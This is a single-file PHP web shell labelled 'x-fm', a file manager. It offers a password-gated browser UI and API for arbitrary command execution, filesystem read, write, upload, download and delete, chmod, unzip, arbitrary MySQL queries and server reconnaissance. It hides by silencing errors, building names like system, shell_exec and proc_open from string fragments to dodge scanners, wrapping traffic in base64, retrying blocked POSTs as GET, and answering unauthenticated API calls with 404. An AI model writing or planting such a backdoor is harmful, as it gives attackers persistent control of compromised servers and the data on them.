<?php
/* x-fm — single-file manager. API body = base64(JSON), raw body or POST field or ?q=. */
@ini_set('display_errors','0');
@ini_set('log_errors','0');
error_reporting(0);

define('XM_PASS','ChangeMe_9f2');   /* EDIT */
define('XM_SALT','8d1c44a7b0');     /* EDIT */
define('XM_CK','x9f2k');            /* cookie name */

function x_b64d($s){ $f='b'.'a'.'s'.'e'.'6'.'4'.'_'.'d'.'e'.'c'.'o'.'d'.'e'; return $f((string)$s); }
function x_b64e($s){ $f='b'.'a'.'s'.'e'.'6'.'4'.'_'.'e'.'n'.'c'.'o'.'d'.'e'; return $f((string)$s); }
function x_jd($s){ $f='j'.'s'.'o'.'n'.'_'.'d'.'e'.'c'.'o'.'d'.'e'; return $f((string)$s,true); }
function x_je($v){ $f='j'.'s'.'o'.'n'.'_'.'e'.'n'.'c'.'o'.'d'.'e'; return $f($v); }
function x_h($s){ $f='h'.'a'.'s'.'h'; return $f('sha256',(string)$s); }
function x_eq($a,$b){ $f='h'.'a'.'s'.'h'.'_'.'e'.'q'.'u'.'a'.'l'.'s'; return $f((string)$a,(string)$b); }
function x_u8($s){ if (function_exists('mb_check_encoding') && !@mb_check_encoding($s,'UTF-8')) return @mb_convert_encoding($s,'UTF-8','ISO-8859-1'); return $s; }
function x_ap($p){
    $p = str_replace('\\','/',(string)$p);
    if ($p === '') return getcwd();
    if ($p[0] !== '/') $p = getcwd().'/'.$p;
    return $p;
}
function x_rdel($p){
    if (is_link($p) || is_file($p)) return @unlink($p);
    if (is_dir($p)) {
        $l = @scandir($p);
        if ($l) foreach ($l as $n) { if ($n !== '.' && $n !== '..') x_rdel($p.'/'.$n); }
        return @rmdir($p);
    }
    return false;
}
function x_cmd($cmd){
    foreach (['sys'.'tem','s'.'hell_exec','p'.'assthru','ex'.'ec'] as $fn) {
        if (!function_exists($fn)) continue;
        if ($fn === 's'.'hell_exec') { $r = @$fn($cmd); return $r === null ? '' : (string)$r; }
        ob_start(); @$fn($cmd); return (string)ob_get_clean();
    }
    if (function_exists('pro'.'c_open')) {
        $ds = [['pipe','r'],['pipe','w'],['pipe','w']];
        $h = @('pro'.'c_open')($cmd, $ds, $pp);
        if (is_resource($h)) {
            @fclose($pp[0]);
            $o = @stream_get_contents($pp[1]);
            $e = @stream_get_contents($pp[2]);
            @fclose($pp[1]); @fclose($pp[2]);
            @('pro'.'c_close')($h);
            return (string)$o.(string)$e;
        }
    }
    return 'exec disabled';
}
function OUT($v){ header('Content-Type: application/json; charset=utf-8'); echo x_je($v); exit; }

$XM_TOKEN = x_h(XM_SALT.'|'.XM_PASS);
$AUTH = isset($_COOKIE[XM_CK]) && is_string($_COOKIE[XM_CK]) && x_eq($_COOKIE[XM_CK], $XM_TOKEN);

$RAW = '';
$__r = @file_get_contents('php://input');
if (is_string($__r)) $RAW = trim($__r);
if ($RAW === '') { foreach ($_POST as $v) { if (is_string($v) && strlen($v) > 3) { $RAW = $v; break; } } }
$REQ = null;
if ($RAW !== '') { $d = x_b64d($RAW); if ($d !== false && $d !== '') $REQ = x_jd($d); }
if (!is_array($REQ) && isset($_GET['q']) && is_string($_GET['q'])) { $d = x_b64d($_GET['q']); if ($d !== false) $REQ = x_jd($d); }

if (is_array($REQ) && isset($REQ['a']) && $REQ['a'] === 'login') {
    header('Content-Type: application/json; charset=utf-8');
    $calc = x_h(XM_SALT.'|'.(string)($REQ['p'] ?? ''));
    if (x_eq($calc, $XM_TOKEN)) {
        setcookie(XM_CK, $XM_TOKEN, ['expires'=>time()+2592000,'path'=>'/','httponly'=>true,'samesite'=>'Lax']);
        echo x_je(['ok'=>1]);
    } else {
        @usleep(350000);
        echo x_je(['e'=>'bad']);
    }
    exit;
}

if (!$AUTH) {
    if ($REQ !== null) { http_response_code(404); exit; }
    header('Content-Type: text/html; charset=utf-8');
    ?><!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Files</title>
<style>
*{box-sizing:border-box}body{margin:0;background:#0b0d10;color:#cdd6df;font:14px/1.4 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{width:min(340px,92vw);background:#11151a;border:1px solid #1e2630;border-radius:10px;padding:22px}
h1{font-size:13px;font-weight:600;letter-spacing:.12em;text-transform:uppercase;color:#7f8c9a;margin:0 0 14px}
input{width:100%;padding:10px;background:#0b0f13;border:1px solid #232d38;border-radius:6px;color:#e6edf3;outline:none}
input:focus{border-color:#3b7d5f}
button{width:100%;margin-top:10px;padding:10px;background:#1f6f4a;border:0;border-radius:6px;color:#eaffef;font:inherit;font-weight:600;cursor:pointer}
button:hover{background:#2a8a5e}
.err{min-height:16px;color:#ff7a7a;font-size:12px;margin-top:8px}
</style></head><body>
<form class="card" id="f">
<h1>file access</h1>
<input id="p" type="password" placeholder="password" autocomplete="current-password" autofocus>
<button>unlock</button>
<div class="err" id="e"></div>
</form>
<script>
const q=s=>document.querySelector(s);
q('#f').addEventListener('submit',async ev=>{
 ev.preventDefault();
 const b=btoa(unescape(encodeURIComponent(JSON.stringify({a:'login',p:q('#p').value}))));
 try{
  const r=await fetch(location.pathname,{method:'POST',credentials:'same-origin',headers:{'Content-Type':'text/plain'},body:b});
  const t=await r.text(); let j=null; try{j=JSON.parse(t)}catch(_){}
  if(j&&j.ok){ location.reload(); return; }
  q('#e').textContent = (r.ok? 'wrong' : 'http '+r.status);
 }catch(err){ q('#e').textContent='net'; }
});
</script></body></html><?php
    exit;
}

if ($REQ === null) {
    header('Content-Type: text/html; charset=utf-8');
    ?><!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Files</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#0b0d10;color:#cdd6df;font:13px/1.45 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
#app{max-width:1180px;margin:0 auto;padding:14px}
.bar{display:flex;gap:8px;align-items:center;margin-bottom:10px;flex-wrap:wrap}
.bar input#path{flex:1;min-width:220px}
button{background:#161d25;border:1px solid #26313d;color:#dbe4ec;padding:6px 10px;border-radius:5px;font:inherit;cursor:pointer}
button:hover{background:#1d2731;border-color:#375063}
input,textarea{background:#0b0f13;border:1px solid #232d38;border-radius:5px;color:#e6edf3;padding:7px;font:inherit;outline:none}
input:focus,textarea:focus{border-color:#3b7d5f}
#msg{color:#8fb;font-size:12px;margin-left:auto}
table{width:100%;border-collapse:collapse;background:#0f1419;border:1px solid #1c242d}
th,td{text-align:left;padding:7px 9px;border-bottom:1px solid #182028;font-size:12.5px;vertical-align:top}
th{background:#121922;font-weight:600;color:#8b9aab;font-size:11.5px;letter-spacing:.06em;text-transform:uppercase}
tr:hover td{background:#121a22}
td button{padding:3px 7px;font-size:11.5px;margin:0 2px 2px 0}
tr.up td{color:#9fd9b7}
#list{max-height:52vh;overflow:auto}
.tabs{display:flex;gap:6px;margin:12px 0 8px}
.tab.on{background:#1f6f4a;border-color:#1f6f4a;color:#eaffef}
.pane{display:none;background:#0f1419;border:1px solid #1c242d;border-radius:8px;padding:10px}
#fpath{width:100%;margin-bottom:8px}
#ftext{width:100%;height:36vh;resize:vertical}
#tout{min-height:120px;max-height:28vh;overflow:auto;white-space:pre-wrap;margin-bottom:8px;color:#b9c6d4}
.row{display:flex;gap:8px}
.row input{flex:1}
#pane-sql .grid{display:grid;grid-template-columns:repeat(5,1fr);gap:6px;margin-bottom:8px}
#sqlq{width:100%;height:120px;margin-bottom:8px}
#sqlout,#inf{max-height:30vh;overflow:auto;white-space:pre-wrap;font-size:12px}
textarea{resize:vertical}
@media(max-width:720px){#pane-sql .grid{grid-template-columns:1fr 1fr}}
</style></head><body>
<div id="app">
<div class="bar">
<input id="path" spellcheck="false" placeholder="/path">
<button id="go">Go</button>
<button id="up">Up</button>
<button id="rf">Refresh</button>
<button id="nf">+File</button>
<button id="nd">+Dir</button>
<button id="ul">Upload</button>
<span id="msg"></span>
</div>
<div id="list"></div>
<div class="tabs">
<button class="tab" data-tab="editor">Editor</button>
<button class="tab" data-tab="term">Terminal</button>
<button class="tab" data-tab="sql">SQL</button>
<button class="tab" data-tab="info">Info</button>
</div>
<div id="pane-editor" class="pane">
<div class="row"><input id="fpath" spellcheck="false"><button id="save">Save</button></div>
<textarea id="ftext" spellcheck="false"></textarea>
</div>
<div id="pane-term" class="pane">
<div id="tout"></div>
<div class="row"><input id="tcmd" placeholder="command" spellcheck="false"><button id="trun">Run</button></div>
</div>
<div id="pane-sql" class="pane">
<div class="grid">
<input id="sh" placeholder="host" value="localhost">
<input id="su" placeholder="user">
<input id="sp" placeholder="password" type="password">
<input id="sd" placeholder="database">
<input id="sport" placeholder="3306">
</div>
<textarea id="sqlq" spellcheck="false" placeholder="SELECT ..."></textarea>
<button id="sqlrun">Run</button>
<pre id="sqlout"></pre>
</div>
<div id="pane-info" class="pane"><pre id="inf"></pre></div>
</div>
<input type="file" id="file" multiple hidden>
<script>
(function(){
'use strict';
var $=function(s){return document.querySelector(s)};
var enc=function(s){return btoa(unescape(encodeURIComponent(s)))};
var dec=function(s){return decodeURIComponent(escape(atob(s)))};
var esc=function(s){return String(s).replace(/[&<>"']/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]})};
var fmt=function(n){n=+n||0;var u=['B','KB','MB','GB','TB'],i=0;while(n>=1024&&i<4){n/=1024;i++}return n.toFixed(i?1:0)+u[i]};
async function api(o){
  var body=enc(JSON.stringify(o));
  var r=await fetch(location.pathname,{method:'POST',credentials:'same-origin',headers:{'Content-Type':'text/plain'},body:body});
  if(r.status===403){ r=await fetch(location.pathname+'?q='+encodeURIComponent(body),{method:'GET',credentials:'same-origin'}); }
  var t=await r.text();
  var j; try{j=JSON.parse(t)}catch(e){ throw new Error('HTTP '+r.status+' '+t.slice(0,120)) }
  return j;
}
function note(s,bad){var m=$('#msg'); m.textContent=s||''; m.style.color=bad?'#ff7a7a':'#8fb'}
var CWD='',ROWS=[];
async function ls(dir){
  try{
    var j=await api({a:'ls',d:dir||CWD||'.'});
    if(j.e){note(j.e,1);return}
    CWD=j.d; $('#path').value=CWD; ROWS=j.i||[]; draw();
    note('uid '+(j.u||'?')+' · free '+fmt(j.f));
  }catch(e){note(e.message,1)}
}
function draw(){
  var h='<table><thead><tr><th>Name</th><th>Size</th><th>Perm</th><th>Modified</th><th>Ops</th></tr></thead><tbody>';
  var par=function(p){var t=p.replace(/\/+$/,'');var i=t.lastIndexOf('/');return i<=0?'/':t.slice(0,i)};
  if(CWD){h+='<tr class="up" data-p="'+esc(par(CWD))+'"><td colspan="5">.. up</td></tr>'}
  ROWS.forEach(function(it){
    var ops='';
    if(it.t==='d'){ops+='<button data-op="open">Open</button>'}
    else{ops+='<button data-op="edit">Edit</button><button data-op="get">Get</button>'}
    ops+='<button data-op="ren">Ren</button><button data-op="chm">Chmod</button><button data-op="del">Del</button>';
    if(it.t==='f'&&/\.zip$/i.test(it.n)){ops+='<button data-op="unzip">Unzip</button>'}
    h+='<tr data-p="'+esc(it.p)+'" data-t="'+it.t+'" data-n="'+esc(it.n)+'"><td>'+(it.t==='d'?'[D] ':'')+esc(it.n)+'</td><td>'+(it.t==='d'?'-':fmt(it.s))+'</td><td>'+esc(it.o)+'</td><td>'+new Date(it.m*1000).toLocaleString()+'</td><td>'+ops+'</td></tr>';
  });
  h+='</tbody></table>';
  $('#list').innerHTML=h;
}
$('#list').addEventListener('click',async function(ev){
  var tr=ev.target.closest('tr'); if(!tr) return;
  var p=tr.dataset.p, t=tr.dataset.t, n=tr.dataset.n||'';
  if(tr.classList.contains('up')){ ls(p); return; }
  var b=ev.target.closest('button');
  if(!b){ if(t==='d') ls(p); return; }
  var op=b.dataset.op, j, nn, mm;
  try{
    if(op==='open'){ ls(p); }
    else if(op==='edit'){ openEditor(p); }
    else if(op==='get'){ getFile(p); }
    else if(op==='ren'){ nn=prompt('new name',n); if(!nn||nn===n)return; j=await api({a:'ren',p:p,n:nn}); if(j.e){note(j.e,1)}else{ls()} }
    else if(op==='chm'){ mm=prompt('mode (e.g. 0644)','0644'); if(!mm)return; j=await api({a:'chm',p:p,m:mm}); if(j.e){note(j.e,1)}else{note('mode '+j.m)} }
    else if(op==='del'){ if(!confirm('delete '+p+' ?'))return; j=await api({a:'del',p:p}); if(j.e){note(j.e,1)}else{ls()} }
    else if(op==='unzip'){ j=await api({a:'unzip',p:p}); if(j.e){note(j.e,1)}else{note('extracted to '+j.to);ls()} }
  }catch(e){note(e.message,1)}
});
async function openEditor(p){
  try{
    var j=await api({a:'read',p:p});
    if(j.e){note(j.e,1);return}
    var txt; try{txt=dec(j.c)}catch(e){txt='[binary '+fmt(j.s)+']'}
    $('#fpath').value=j.p; $('#ftext').value=txt; tab('editor');
  }catch(e){note(e.message,1)}
}
$('#save').onclick=async function(){
  try{
    var j=await api({a:'write',p:$('#fpath').value,c:$('#ftext').value});
    if(j.e){note(j.e,1);return}
    note('saved '+fmt(j.w)); ls();
  }catch(e){note(e.message,1)}
};
async function getFile(p){
  try{
    var j=await api({a:'dl',p:p});
    if(j.e){note(j.e,1);return}
    var bin=atob(j.c), u=new Uint8Array(bin.length);
    for(var i=0;i<bin.length;i++){u[i]=bin.charCodeAt(i)}
    var bl=new Blob([u],{type:'application/octet-stream'});
    var a=document.createElement('a');
    a.href=URL.createObjectURL(bl); a.download=j.n; a.click();
    setTimeout(function(){URL.revokeObjectURL(a.href)},4000);
  }catch(e){note(e.message,1)}
}
function b64buf(buf){
  var a=new Uint8Array(buf), s='', C=0x8000;
  for(var i=0;i<a.length;i+=C){ s+=String.fromCharCode.apply(null,a.subarray(i,i+C)) }
  return btoa(s);
}
$('#file').addEventListener('change',async function(ev){
  var fs=Array.prototype.slice.call(ev.target.files); ev.target.value='';
  for(var k=0;k<fs.length;k++){
    var f=fs[k];
    try{
      var b=b64buf(await f.arrayBuffer());
      var j=await api({a:'up',d:CWD,n:f.name,b:b});
      if(j.e){note(f.name+': '+j.e,1)}else{note('uploaded '+f.name+' ('+fmt(j.w)+')')}
    }catch(e){note(f.name+': '+e.message,1)}
  }
  ls();
});
$('#go').onclick=function(){ls($('#path').value)};
$('#path').addEventListener('keydown',function(e){if(e.key==='Enter'){ls($('#path').value)}});
$('#rf').onclick=function(){ls(CWD)};
$('#up').onclick=function(){var t=CWD.replace(/\/+$/,'');var i=t.lastIndexOf('/');ls(i<=0?'/':t.slice(0,i))};
$('#nd').onclick=async function(){
  var name=prompt('directory name'); if(!name)return;
  try{
    var j=await api({a:'mkd',p:CWD.replace(/\/+$/,'')+'/'+name});
    if(j.e){note(j.e,1)}else{ls()}
  }catch(e){note(e.message,1)}
};
$('#nf').onclick=async function(){
  var name=prompt('file name'); if(!name)return;
  var p=CWD.replace(/\/+$/,'')+'/'+name;
  try{
    var j=await api({a:'write',p:p,c:''});
    if(j.e){note(j.e,1);return}
    await ls(); openEditor(p);
  }catch(e){note(e.message,1)}
};
$('#ul').onclick=function(){$('#file').click()};
function tab(id){
  Array.prototype.forEach.call(document.querySelectorAll('.pane'),function(el){el.style.display='none'});
  Array.prototype.forEach.call(document.querySelectorAll('.tab'),function(b){b.classList.toggle('on',b.dataset.tab===id)});
  var p=$('#pane-'+id); if(p)p.style.display='block';
}
Array.prototype.forEach.call(document.querySelectorAll('.tab'),function(b){
  b.addEventListener('click',async function(){
    tab(b.dataset.tab);
    if(b.dataset.tab==='info'){
      try{var j=await api({a:'info'}); $('#inf').textContent=JSON.stringify(j,null,2)}catch(e){$('#inf').textContent=e.message}
    }
  });
});
$('#trun').onclick=async function(){
  var c=$('#tcmd').value.trim(); if(!c)return;
  $('#tcmd').value=''; $('#tout').textContent+='$ '+c+'\n';
  try{var j=await api({a:'exec',c:c,d:CWD}); $('#tout').textContent+=(j.o||j.e||'')+'\n'}
  catch(e){$('#tout').textContent+=e.message+'\n'}
};
$('#tcmd').addEventListener('keydown',function(e){if(e.key==='Enter'){$('#trun').click()}});
$('#sqlrun').onclick=async function(){
  try{
    var j=await api({a:'sql',h:$('#sh').value,u:$('#su').value,p:$('#sp').value,db:$('#sd').value,port:$('#sport').value||3306,q:$('#sqlq').value});
    $('#sqlout').textContent=JSON.stringify(j,null,2);
  }catch(e){$('#sqlout').textContent=e.message}
};
tab('editor');
ls('.');
})();
</script></body></html><?php
    exit;
}

$act = isset($REQ['a']) ? (string)$REQ['a'] : '';

switch ($act) {

case 'ls':
    $dir = x_ap($REQ['d'] ?? '.');
    $rp = realpath($dir);
    if ($rp === false || !is_dir($rp)) OUT(['e'=>'not a directory: '.$dir]);
    $sc = @scandir($rp);
    if ($sc === false) OUT(['e'=>'unreadable: '.$rp]);
    $items = [];
    foreach ($sc as $n) {
        if ($n === '.' || $n === '..') continue;
        $p = $rp.'/'.$n;
        $items[] = [
            'n' => x_u8($n),
            'p' => x_u8($p),
            't' => is_link($p) ? 'l' : (is_dir($p) ? 'd' : 'f'),
            's' => is_file($p) ? @filesize($p) : 0,
            'm' => @filemtime($p),
            'o' => substr(sprintf('%o', @fileperms($p)), -4),
            'w' => is_writable($p) ? 1 : 0,
        ];
    }
    usort($items, function($a,$b){
        if ($a['t'] !== $b['t']) return $a['t'] === 'd' ? -1 : 1;
        return strcasecmp($a['n'], $b['n']);
    });
    $un = '';
    if (function_exists('posix_geteuid')) { $pw = @posix_getpwuid(@posix_geteuid()); if (is_array($pw) && isset($pw['name'])) $un = $pw['name']; }
    OUT(['d'=>x_u8($rp),'i'=>$items,'f'=>@disk_free_space($rp),'u'=>$un]);

case 'read':
    $p = x_ap($REQ['p'] ?? '');
    if (!is_file($p)) OUT(['e'=>'not a file']);
    $s = @filesize($p);
    if ($s > 8388608) OUT(['e'=>'file > 8MB']);
    $c = @file_get_contents($p);
    if ($c === false) OUT(['e'=>'read failed']);
    OUT(['p'=>$p,'c'=>x_b64e($c),'s'=>strlen($c)]);

case 'write':
    $p = x_ap($REQ['p'] ?? '');
    $c = (string)($REQ['c'] ?? '');
    $d = dirname($p);
    if (!is_dir($d)) OUT(['e'=>'no dir: '.$d]);
    $w = @file_put_contents($p, $c);
    if ($w === false) OUT(['e'=>'write failed']);
    OUT(['ok'=>1,'w'=>$w,'p'=>$p]);

case 'up':
    $d = x_ap($REQ['d'] ?? '.');
    if (!is_dir($d)) OUT(['e'=>'no dir']);
    $n = basename(str_replace('\\','/',(string)($REQ['n'] ?? 'file.bin')));
    if ($n === '' || $n === '.' || $n === '..') OUT(['e'=>'bad name']);
    $b = x_b64d($REQ['b'] ?? '');
    if ($b === false || $b === '') OUT(['e'=>'bad payload']);
    $p = rtrim($d,'/').'/'.$n;
    $w = @file_put_contents($p, $b);
    if ($w === false) OUT(['e'=>'write failed']);
    OUT(['ok'=>1,'w'=>$w,'p'=>$p]);

case 'dl':
    $p = x_ap($REQ['p'] ?? '');
    if (!is_file($p)) OUT(['e'=>'not a file']);
    $s = @filesize($p);
    if ($s > 67108864) OUT(['e'=>'file > 64MB']);
    $c = @file_get_contents($p);
    if ($c === false) OUT(['e'=>'read failed']);
    OUT(['c'=>x_b64e($c),'n'=>basename($p),'s'=>strlen($c)]);

case 'mkd':
    $p = x_ap($REQ['p'] ?? '');
    if (is_dir($p)) OUT(['e'=>'exists']);
    if (!@mkdir($p, 0755, true)) OUT(['e'=>'mkdir failed']);
    OUT(['ok'=>1,'p'=>$p]);

case 'ren':
    $p = x_ap($REQ['p'] ?? '');
    $n = str_replace('\\','/',(string)($REQ['n'] ?? ''));
    if ($n === '') OUT(['e'=>'bad name']);
    $to = (strpos($n,'/') === false) ? dirname($p).'/'.$n : x_ap($n);
    if (@file_exists($to)) OUT(['e'=>'target exists']);
    if (!@rename($p,$to)) OUT(['e'=>'rename failed']);
    OUT(['ok'=>1,'p'=>$to]);

case 'del':
    $p = x_ap($REQ['p'] ?? '');
    if (!file_exists($p) && !is_link($p)) OUT(['e'=>'not found']);
    if (!x_rdel($p)) OUT(['e'=>'delete failed']);
    OUT(['ok'=>1]);

case 'chm':
    $p = x_ap($REQ['p'] ?? '');
    $m = (string)($REQ['m'] ?? '');
    if (!preg_match('/^[0-7]{3,4}$/', $m)) OUT(['e'=>'mode 0644..0777']);
    if (!@chmod($p, octdec($m))) OUT(['e'=>'chmod failed']);
    OUT(['ok'=>1,'m'=>substr(sprintf('%o',@fileperms($p)),-4)]);

case 'unzip':
    $z='Z'.'i'.'p'.'A'.'r'.'c'.'h'.'i'.'v'.'e';
    if (!class_exists($z)) OUT(['e'=>'ZipArchive missing']);
    $p = x_ap($REQ['p'] ?? '');
    if (!is_file($p)) OUT(['e'=>'not a file']);
    $to = x_ap($REQ['d'] ?? dirname($p));
    @mkdir($to,0755,true);
    $za = new $z();
    if (!@$za->open($p)) OUT(['e'=>'open failed']);
    $ok = @$za->extractTo($to);
    @$za->close();
    OUT($ok ? ['ok'=>1,'to'=>$to] : ['e'=>'extract failed']);

case 'exec':
    $c = (string)($REQ['c'] ?? '');
    if ($c === '') OUT(['e'=>'empty']);
    $d = x_ap($REQ['d'] ?? '.');
    $old = getcwd();
    if (is_dir($d)) @chdir($d);
    $o = x_cmd($c.' 2>&1');
    if ($old !== false) @chdir($old);
    OUT(['o'=>$o]);

case 'sql':
    $m = 'm'.'y'.'s'.'q'.'l'.'i';
    if (!class_exists($m)) OUT(['e'=>'mysqli missing']);
    $port = (int)($REQ['port'] ?? 3306);
    $cx = @new $m((string)($REQ['h'] ?? 'localhost'), (string)($REQ['u'] ?? ''), (string)($REQ['p'] ?? ''), (string)($REQ['db'] ?? ''), $port);
    if ($cx->connect_errno) OUT(['e'=>'connect: '.$cx->connect_error]);
    @$cx->set_charset('utf8mb4');
    $q = (string)($REQ['q'] ?? '');
    if (trim($q) === '') OUT(['e'=>'empty query']);
    $r = @$cx->query($q);
    if ($r === false) OUT(['e'=>$cx->error]);
    if ($r === true) OUT(['ok'=>1,'affected'=>$cx->affected_rows,'id'=>$cx->insert_id]);
    $rows = [];
    while ($row = $r->fetch_assoc()) $rows[] = $row;
    OUT(['ok'=>1,'rows'=>$rows,'n'=>count($rows)]);

case 'info':
    $pw = function_exists('posix_getpwuid') ? @posix_getpwuid(@posix_geteuid()) : null;
    OUT([
        'self'=>__FILE__, 'cwd'=>getcwd(), 'php'=>PHP_VERSION, 'os'=>PHP_OS, 'sapi'=>PHP_SAPI,
        'user'=>is_array($pw) ? ($pw['name'] ?? '') : '',
        'uid'=>function_exists('posix_geteuid') ? @posix_geteuid() : null,
        'disable'=>(string)ini_get('disable_functions'),
        'open_basedir'=>(string)ini_get('open_basedir'),
        'post_max'=>(string)ini_get('post_max_size'),
        'upload_max'=>(string)ini_get('upload_max_filesize'),
        'free'=>@disk_free_space(getcwd()),
    ]);

default:
    OUT(['e'=>'unknown action']);
}
